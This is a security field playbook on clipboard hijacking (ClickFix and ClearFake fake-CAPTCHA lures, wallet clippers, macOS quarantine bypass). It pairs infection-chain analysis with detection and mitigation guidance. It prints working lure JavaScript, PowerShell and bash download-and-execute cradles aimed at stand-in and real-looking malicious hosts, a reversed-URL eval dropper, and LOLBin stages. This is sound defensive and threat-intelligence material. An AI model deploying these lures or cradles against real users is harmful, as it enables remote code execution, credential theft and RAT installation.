# Clipboard Hijacking (Pastejacking) — Operator Field Playbook

Clipboard hijacking (pastejacking) weaponizes the copy-paste habit: a web page or any JavaScript-capable context (browser, Electron app, desktop helper) writes attacker text into the system clipboard, then social-engineers the victim into pasting it into Win+R, Win+X → PowerShell, cmd.exe, or Terminal. No attachment is opened and no file is downloaded, so attachment/macro scanners rarely fire. Observed downstream payloads include NetSupport RAT, Latrodectus, Lumma Stealer, PureHVNC, and crypto clippers.

## Baseline pastejacking delivery

**When to use:** Assessing whether a host's browser/user has been coerced into executing clipboard-supplied commands; building a detection or a controlled reproduction in a lab.

**Preconditions:** Victim on Windows (Run dialog) or macOS (Terminal); Clipboard API permission granted in browser; victim follows on-screen instructions.

**Actions**

1. Identify the lure class: typosquatted/compromised site, fake CAPTCHA, IUAM-style verification page, Discord invite page, or a fake installer mirror.
2. Determine which clipboard API is in use — legacy `document.execCommand('copy')` or async `navigator.clipboard.writeText`.
3. Confirm the mismatch: visible text vs. actual clipboard content.
4. Confirm the delivery prompt: "Win+R → paste → Enter", "Win+X → PowerShell (Admin)", or "open Terminal → paste → Enter".
5. Capture the copied payload verbatim from the clipboard at the moment of copy (clipboard timeline / EDR clipboard sensor) before the user pastes.
6. Correlate the paste with the resulting process creation and network egress.

**Minimal PoC (lab only)**

```
function copyPayload() {
  const payload = `powershell -nop -w hidden -enc `; // hidden PowerShell one-liner
  navigator.clipboard.writeText(payload)
    .then(() => alert('Now press Win+R, paste and hit Enter to fix the problem.'));
}
```

## ClickFix / ClearFake execution chain

**When to use:** Triaging an endpoint where the browser spawned PowerShell within seconds of a page load, or building a ClickFix lure kit for authorized testing.

**Preconditions:** Windows host, `powershell.exe` not blocked by AppLocker/WDAC; user runs the pasted command in Run/cmd/PowerShell.

**Actions**

1. Confirm the ClearFake script path: injected JS calls an `unsecuredCopyToClipboard()` helper that stores a Base64-encoded PowerShell one-liner.
2. Decode the Base64 blob recovered from clipboard or RunMRU to obtain the real command.
3. Replay the command in a sandbox to enumerate the download URL, the drop path, and the loader chain.
4. Map the persistence mechanism (scheduled task, Startup LNK, registry Run).
5. Identify the final payload family (NetSupport / Latrodectus / Lumma) and its C2.

**NetSupport RAT chain (as observed)**

```
powershell -nop -w hidden -enc
# ↓ Decodes to:
Invoke-WebRequest -Uri https://evil.site/f.zip -OutFile %TEMP%\f.zip ;
Expand-Archive %TEMP%\f.zip -DestinationPath %TEMP%\f ;
%TEMP%\f\jp2launcher.exe # Sideloads msvcp140.dll
```

1. `jp2launcher.exe` (legitimate Java WebStart binary) resolves `msvcp140.dll` from its own directory — classic DLL sideloading.
2. The malicious DLL resolves APIs via `GetProcAddress`, downloads `data_3.bin` and `data_4.bin` with `curl.exe`.
3. Payloads are decrypted with the rolling XOR key `https://google.com/`.
4. Final shellcode is injected and `client32.exe` (NetSupport RAT) is unpacked to `C:\ProgramData\SecurityCheck_v1\`.

**Latrodectus loader**

```
powershell -nop -enc # Cloud Identificator: 2031
```

1. Downloads `la.txt` with `curl.exe`.
2. Executes the JScript downloader inside `cscript.exe`.
3. Fetches an MSI payload, drops `libcef.dll` beside a signed application → DLL sideloading → shellcode → Latrodectus.

**Lumma Stealer via MSHTA**

```
mshta https://iplogger.co/xxxx =+\\xxx
```

1. `mshta` launches a hidden PowerShell script.
2. Retrieves `PartyContinued.exe`, extracts `Boat.pst` (CAB).
3. Reconstructs `AutoIt3.exe` via `extrac32` + file concatenation, runs a `.a3x` script.
4. Exfiltrates browser credentials to `sumeriavgv.digital`.

## ClickFix without file download: PowerShell → JS eval → Startup LNK

**When to use:** Hunting chains where no archive is fetched but a persistent JavaScript dropper appears in `%TEMP%` and a Startup LNK is created.

**Preconditions:** Windows host with `wscript.exe`/`cscript.exe` enabled; user pastes into Run dialog.

**Actions**

1. Look for the process tree `explorer.exe → powershell.exe -c → wscript.exe <path>\a.js` (or `cscript.exe`).
2. Extract the `a.js` file; decode the reversed URL and the daily C2 selector.
3. Enumerate the C2 pool and compute which domain the sample selects for a given date.
4. Remove persistence: Startup LNK + `%TEMP%\a.js` + any registry Run value.
5. Block the resolved C2 hostnames at DNS/proxy.

**Observed one-liner (verbatim)**

```
powershell -c "$j=$env:TEMP+'\a.js';sc $j 'a=new
ActiveXObject(\"MSXML2.XMLHTTP\");a.open(\"GET\",\"63381ba/kcilc.ellrafdlucolc//:sptth\".split(\"\").reverse().join(\"\"),0);a.send();eval(a.responseText);';wscript $j" Prеss Entеr
```

**Daily C2 rotation fragment**

```
function getURL() {
  var C2_domain_list = ['stathub.quest','stategiq.quest','mktblend.monster','dsgnfwd.xyz','dndhub.xyz'];
  var current_datetime = new Date().getTime();
  var no_days = getDaysDiff(0, current_datetime);
  return 'https://'
    + getListElement(C2_domain_list, no_days)
    + '/Y/?t=' + current_datetime
    + '&v=5&p=' + encodeURIComponent(user_name + '_' + pc_name + '_' + first_infection_datetime);
}
```

Notes: URL reversed at runtime to defeat casual inspection; the JS persists itself via a Startup LNK invoking WScript/CScript; next stage deploys a loader that installs persistence and pulls a RAT (e.g. PureHVNC), often pinning TLS to a hardcoded certificate and chunking traffic.

## IUAM-style verification pages (ClickFix Generator)

**When to use:** Building or auditing fake "Just a moment…" / CDN verification pages that coerce copy-to-console; detecting them at web and endpoint level.

**Preconditions:** Controlled domain or compromised site; the lure must render its own DOM (Tailwind CDN or inline CSS).

**Actions**

1. Detect OS branching via `navigator.userAgent` — Windows PowerShell/CMD payload vs. macOS Terminal payload, with a benign no-op decoy for unsupported OS.
2. Confirm the copy trigger fires on benign UI events (checkbox "I am human" / "Copy" button) and that the visible text differs from the clipboard content.
3. Confirm mobile blocking and the popover step-by-step instructions (Windows: Win+R → paste → Enter; macOS: open Terminal → paste → Enter).
4. On macOS, expect `nohup bash -lc '...' >/dev/null 2>&1 &` so execution survives terminal close.
5. For in-place takeover, fetch the lure and check whether the site overwrites `document.documentElement.innerHTML`.

**Clipboard mismatch + OS-aware branching (verbatim)**

```
I am human
If the copy fails, click the checkbox again.

const ua = navigator.userAgent;
const isWin = ua.includes('Windows');
const isMac = /Mac|Macintosh|Mac OS X/.test(ua);
const psWin = `powershell -nop -w hidden -c "iwr -useb https://example[.]com/cv.bat|iex"`;
const shMac = `nohup bash -lc 'curl -fsSL https://example[.]com/p | base64 -d | bash' >/dev/null 2>&1 &`;
const shown = 'copy this: echo ok'; // benign-looking string on screen
const real = isWin ? psWin : (isMac ? shMac : 'echo ok');

function copyReal() {
  // UI shows a harmless string, but clipboard gets the real command
  navigator.clipboard.writeText(real).then(()=>{
    document.getElementById('tip').textContent = 'Now press Win+R (or open Terminal on macOS), paste and hit Enter.';
  });
}
document.getElementById('chk').addEventListener('click', copyReal);
```

**In-place page takeover (verbatim)**

```
(async () => {
  const html = await (await fetch('https://attacker[.]tld/clickfix.html')).text();
  document.documentElement.innerHTML = html; // overwrite DOM
  const s = document.createElement('script');
  s.src = 'https://cdn.tailwindcss.com'; // apply Tailwind styles
  document.head.appendChild(s);
})();
```

## 2026 fake CAPTCHA / ClearFake evolutions

**When to use:** Detecting ClearFake injections in WordPress estates and triaging chains that delegate execution to signed script hosts instead of `mshta`.

**Preconditions:** WordPress site already compromised; outbound access to jsDelivr/GitHub/Cloudflare Workers or blockchain RPC endpoints.

**Actions**

1. Inspect compromised WordPress pages for injected loader JS that chains external hosts (Cloudflare Workers, GitHub/jsDelivr) and blockchain "etherhiding" calls (e.g. POST to Binance Smart Chain API endpoints such as `bsc-testnet.drpc[.]org`) to pull current lure logic.
2. Flag fake CAPTCHA overlays that instruct the user to copy/paste a one-liner (T1204.004) rather than download anything.
3. Alert on signed-LOLBAS execution where `WScript.exe` runs `SyncAppvPublishingServer.vbs` with wildcarded aliases or external URLs.
4. Look for pure PowerShell download cradles (`iex(irm ...)`, `WinHttp.WinHttpRequest.5.1`) writing temp `.ps1` files.

**Signed script host stage (verbatim)**

```
"C:\WINDOWS\System32\WScript.exe" "C:\WINDOWS\system32\SyncAppvPublishingServer.vbs" "n;&(gal i*x)(&(gcm *stM*) 'cdn.jsdelivr[.]net/gh/grading-chatter-dock73/vigilant-bucket-gui/p1lot')"
```

`SyncAppvPublishingServer.vbs` is signed and normally used by App-V; paired with `WScript.exe` and unusual arguments (`gal`/`gcm` aliases, wildcarded cmdlets, jsDelivr URLs) it becomes a high-signal stage.

**PowerShell download cradles (verbatim)**

```
"C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -c iex(irm 158.94.209[.]33 -UseBasicParsing)
"C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -w h -c "$w=New-Object -ComObject WinHttp.WinHttpRequest.5.1;$w.Open('GET','https[:]//cdn[.]jsdelivr[.]net/gh/www1day7/msdn/fase32',0);$w.Send();$f=$env:TEMP+'\FVL.ps1';$w.ResponseText>$f;powershell -w h -ep bypass -f $f"
```

## June 2026 ClickFix tradecraft patterns

**When to use:** Building resilient detections when no single command string is stable; writing EDR/sigma rules that generalize across variants.

**Preconditions:** Telemetry must cover process creation, command line, and outbound network.

**Actions**

1. Detect the composite signal rather than exact strings: user-assisted paste-and-run + trusted interpreter/LOLBin + obfuscated flags + remote retrieval + immediate execution.
2. Detect paste-confirmation callbacks.
3. Detect fake verification comment suffixes in one-liners.
4. Detect dynamic URL reconstruction.
5. Detect masqueraded installer names with unusual casing and Unicode-like flag characters.
6. Detect caret-escaped LOLBin chains in `cmd.exe`.

**Observed patterns (verbatim)**

```
curl -fsS -4 --connect-timeout 5 --max-time 10 -X POST ... /api/metrics/run?event=pasted
```

```
# Security check ✔️ I'm not a robot Verification ID: 138105
```

```
iex(irm(('ccud'+'mcx')+('.x'+'yz/u')))
```

```
"C:\WINDOWS\system32\msIeXec.exe" -PAcKᵃGE http://... /Q
```

Caret-escaped chains hide keywords such as `s^t^a^r^t`, `^c^u^r^l^`, `^m^s^h^t^a^`, start the nested shell minimized, save attacker content with a benign extension such as `.pdf`, and execute it through `mshta`.

## Crypto wallet clippers

**When to use:** Investigating a host with a suspicious resident process, or building regex content rules for wallet-address replacement.

**Preconditions:** Clipboard-read access (user-level is sufficient); victim copies a wallet address before pasting.

**Actions**

1. Locate the resident clipper process — typically a hidden window registered with `AddClipboardFormatListener`.
2. On each clipboard update the sample performs: `OpenClipboard` → `GetClipboardData` → `EmptyClipboard` → `SetClipboardData`.
3. Extract the embedded wallet tables (modern samples may embed thousands of addresses per currency to reduce reputation burn).
4. Diff the victim's intended address against what actually landed in the paste target.
5. Hunt for the associated drop/persistence artifacts.

**Wallet-address hunting regexes**

```
\b(bc1)[A-Za-z0-9]{26,45}\b
\b(1)[A-Za-z0-9]{26,35}\b
\b(3)[A-Za-z0-9]{26,35}\b
\b(0x)[A-Za-z0-9]{40,46}\b
\b(addr1)[A-Za-z0-9]{26,108}\b
\b[A-Za-z0-9]{44}\b
```

**Observed persistence pattern**

```
Copy payload to %APPDATA%\silke\silke.exe
Create LNK under %APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\
```

## macOS quarantine removal + LaunchAgent persistence

**When to use:** Cleaning a macOS host that executed an "unlocker.command" helper; detecting social-engineered Gatekeeper bypasses.

**Preconditions:** Victim explicitly right-clicks → Open and approves the damaged/unidentified-developer warning. This is not a Gatekeeper exploit — it depends on the `com.apple.quarantine` xattr.

**Actions**

1. Find the helper script and the nearby `.app` it launches.
2. Execute the removal/launch sequence only in a sandbox, or replicate the xattr query for triage:
   - `xattr -l /path/to/app`
3. After execution, expect the clipper to persist as the current user via:
   - `~/launch.sh` — wrapper script
   - `~/Library/LaunchAgents/com.example..plist` — LaunchAgent with `RunAtLoad` and `KeepAlive`
4. Expect a self-healing watchdog that re-writes the LaunchAgent and wrapper roughly every 30 seconds.

**Helper script (verbatim)**

```
/usr/bin/xattr -cr "$chosen"
/usr/bin/open "$chosen"
```

**Safe cleanup order (critical)**

1. Kill the active clipper process first.
2. Unload/delete the LaunchAgent plist.
3. Delete `~/launch.sh` and the copied payload.

Removing the plist before killing the process allows immediate recreation.

## macOS forced copy buttons with appended payloads

**When to use:** Auditing clone installer sites (e.g. Homebrew mirrors) for copy-button overrides.

**Preconditions:** The page must prevent text selection so the user cannot copy only the visible string.

**Actions**

1. Confirm the copy button is a forced handler that writes more than the visible text.
2. Recover the clipboard content — expected installer command plus an appended Base64 stage.
3. Note the classic appended shape: `...; echo <b64> | base64 -d | sh`.

## Delivery via fake reputation

**When to use:** Assessing why a technically simple binary succeeds; building user-awareness messaging.

**Preconditions:** Attacker-controlled listings and profiles.

**Actions**

1. Enumerate the distribution layer signals: fake GitHub stars/forks, SourceForge reviews and download counts, YouTube tutorial comments and view counts, benign-looking VirusTotal comments and votes.
2. Check whether the binary was made to appear trustworthy before execution.
3. Report/flag the listings and the hosting accounts; treat downloads as tainted.

**Bundle traits to check**

| Trait | Indicator |
|---|---|
| Thin loader + nested payload | Visible exe is a fake trading/"profit" tool; real clipper is a nested binary (e.g. .NET loader launching a Rust payload) |
| Archive padding | Archive/fake-software bundle with many unused files plus a small launcher starting a nested binary |
| Persistence | New LNK/executable creation followed by wallet-address clipboard rewrites |

## Detection and hunting

**When to use:** Building or validating coverage for pastejacking abuse; standing up correlations before an incident.

**Preconditions:** Clipboard telemetry (EDR or Windows Event Log channel where available), Security event log with 4688/4663, Sysmon, proxy/DNS logs, RunMRU collection.

**Windows telemetry map**

| Source | Look for |
|---|---|
| `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU` | Win+R command history with unusual Base64 / obfuscated entries |
| Security 4688 | `ParentImage == explorer.exe` and `NewProcessName` in { `powershell.exe`, `wscript.exe`, `mshta.exe`, `curl.exe`, `cmd.exe` } |
| Security 4663 | File creation under `%LocalAppData%\Microsoft\Windows\WinX\` or temp folders immediately before the 4688 event |
| EDR clipboard sensor | Clipboard Write followed immediately by a new PowerShell process |
| Process tree | `explorer.exe → powershell.exe -c → wscript.exe \a.js` (or `cscript.exe`) |
| Startup artifacts | LNK in `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\` invoking WScript/CScript with a JS path under `%TEMP%`/`%APPDATA%` |
| Command line | `.split('').reverse().join('')`, `eval(a.responseText)`, `powershell -NoProfile -NonInteractive -Command -` with large stdin payloads |
| Scheduled Tasks | LOLBins such as `regsvr32 /s /i:--type=renderer "%APPDATA%\Microsoft\SystemCertificates\...dll"` under updater-looking paths (e.g. `\GoogleSystem\GoogleUpdater`) |
| Network | Daily-rotating hosts matching `.../Y/?t=&v=5&p=` |

**Web-side indicators**

| Layer | Signal |
|---|---|
| Page content | Clipboard API bound to verification widgets; displayed text ≠ clipboard payload; `navigator.userAgent` branching; Tailwind + full-page DOM replacement |
| Script | `unsecuredCopyToClipboard()`, `navigator.clipboard.writeText`, `document.execCommand('copy')` inside injected loader JS |
| Infra | Cloudflare Workers, GitHub/jsDelivr, and blockchain RPC endpoints (`bsc-testnet.drpc[.]org`) contacted from the page or from script hosts |
| Signatures | `SyncAppvPublishingServer.vbs`, `WinHttp.WinHttpRequest.5.1`, `-UseBasicParsing`, `%TEMP%\FVL.ps1`, raw-IP `iex(irm ...)` |

**macOS indicators**

| Source | Signal |
|---|---|
| Terminal/iTerm | Spawning `bash` / `curl` / `base64 -d` with `nohup` near browser events; background jobs surviving terminal close |
| Filesystem | `~/launch.sh`, `~/Library/LaunchAgents/com.example..plist`, `*.command` helpers, `xattr -cr` invocations |
| Persistence | LaunchAgent with `RunAtLoad` + `KeepAlive`; plist recreated within ~30s of deletion (watchdog) |

**Clipboard–process–network correlation**

1. Capture clipboard write events with the exact text.
2. Detect a paste into Run/Terminal.
3. Detect the immediate child process of `explorer.exe` or the shell.
4. Confirm outbound connections from that process within minutes.

## Mitigation controls

**When to use:** Hardening endpoints and browsers; building preventive policy.

**Preconditions:** Browser enterprise policy support; PowerShell CLM/Execution Policy; Windows Defender Application Control or equivalent.

**Actions**

1. Browser hardening — disable clipboard write access (`dom.events.asyncClipboard.clipboardItem` etc.) or require an explicit user gesture.
2. Awareness — instruct users to type sensitive commands manually or paste into a text editor first; teach the "paste into a blank editor" habit.
3. PowerShell — Constrained Language Mode, Execution Policy, and application control to block arbitrary one-liners.
4. Network — block outbound requests to known pastejacking and malware C2 domains; sinkhole jsDelivr/GitHub raw abuse paths where feasible.
5. Alert on signed-script LOLBAS (WScript/cscript/mshta) executing with external URLs or obfuscated alias strings.
6. Block/alert on `%TEMP%` `.ps1` creation immediately followed by hidden-window PowerShell execution.
